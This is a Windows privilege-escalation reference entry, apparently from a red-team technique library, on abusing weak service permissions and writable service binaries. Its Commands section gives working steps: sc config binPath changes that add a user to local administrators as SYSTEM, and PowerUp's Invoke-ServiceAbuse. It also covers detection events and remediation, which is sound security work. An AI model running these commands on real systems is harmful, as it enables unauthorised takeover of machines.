---
id: PE-WEAK-SERVICE-PERMS
title: "Weak Service Permissions & Writable Service Binary Abuse"
category: privilege-escalation
attack: ["T1543.003", "T1574.010", "T1574.011"]
platforms: ["windows"]
tags: ["windows-services", "binpath", "service-change-config", "writable-binary", "localsystem"]
tools: ["accesschk", "sc", "powerup", "icacls"]
risk: high
---
# Weak Service Permissions & Writable Service Binary Abuse

> **ATT&CK:** T1543.003, T1574.010, T1574.011 · **Category:** Privilege Escalation · **Platforms:** windows · **OPSEC risk:** high

## Overview

Windows services usually run as LocalSystem. When a standard user holds SERVICE_CHANGE_CONFIG (or SERVICE_ALL_ACCESS) over a service, or has write/modify rights to the service's executable or its containing directory, they can make that service run arbitrary code as SYSTEM - either by reconfiguring its binPath or by overwriting the service binary and restarting it. This is distinct from unquoted service paths and is one of the most common Windows local privilege escalations surfaced by automated enumeration.

## Commands

```bash
# Inspect the service's binary path and the account it runs under (BINARY_PATH_NAME, SERVICE_START_NAME - look for LocalSystem).
sc qc <SERVICE>
# Enumerate services the current user can modify (SERVICE_CHANGE_CONFIG / WRITE_DAC / SERVICE_ALL_ACCESS).
accesschk.exe -accepteula -uwcqv "<USER>" *
# Check whether the service binary (or its directory) is writable by the current user, enabling direct binary replacement.
accesschk.exe -accepteula -quvw "C:\Path\To\service.exe"
# Reconfigure a modifiable service to run an arbitrary command as SYSTEM (note the required space after 'binPath=').
sc config <SERVICE> binPath= "C:\Windows\System32\cmd.exe /c net localgroup administrators <USER> /add"
# Restart to execute the new binPath as SYSTEM; if start rights are missing, trigger via reboot or a dependent service.
sc stop <SERVICE> & sc start <SERVICE>
# PowerUp automatically finds modifiable services and abuses one to add a user to local administrators.
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Get-ModifiableService; Invoke-ServiceAbuse -Name '<SERVICE>' -UserName '<DOMAIN>\<USER>'"
```

## Detection & OPSEC

Service configuration changes are high-signal and well-logged. The System event log records Event ID 7040 (service start-type changed) and 7045 (new service installed); the Security log records 4697 (service installed) and object-access changes (4670/4719 where configured); Sysmon Event ID 13 captures registry writes under HKLM\SYSTEM\CurrentControlSet\Services. A service whose ImagePath becomes cmd.exe/powershell.exe, or services.exe spawning cmd.exe/powershell as a child, is strongly anomalous and readily alertable in EDR. Binary replacement additionally produces FileCreate/modify telemetry on the service executable. Loud: sc config and service abuse are among the most reliably detected Windows privilege-escalation signals.

## Remediation

Apply least privilege to service objects and binaries: ensure standard users have no write/modify rights on service executables or their directories (audit with accesschk / icacls), and tighten service DACLs so non-administrators cannot hold SERVICE_CHANGE_CONFIG (review via sc sdshow / sc sdset). Run services under low-privileged or group Managed Service Accounts (gMSA) rather than LocalSystem where possible. Continuously enumerate modifiable services with PowerUp/accesschk as part of hardening, and monitor Event IDs 7045/4697/7040 plus Sysmon 13 for service-config and ImagePath changes, alerting on services configured to launch command interpreters.

## References

- https://attack.mitre.org/techniques/T1574/010/
- https://attack.mitre.org/techniques/T1543/003/
- https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html

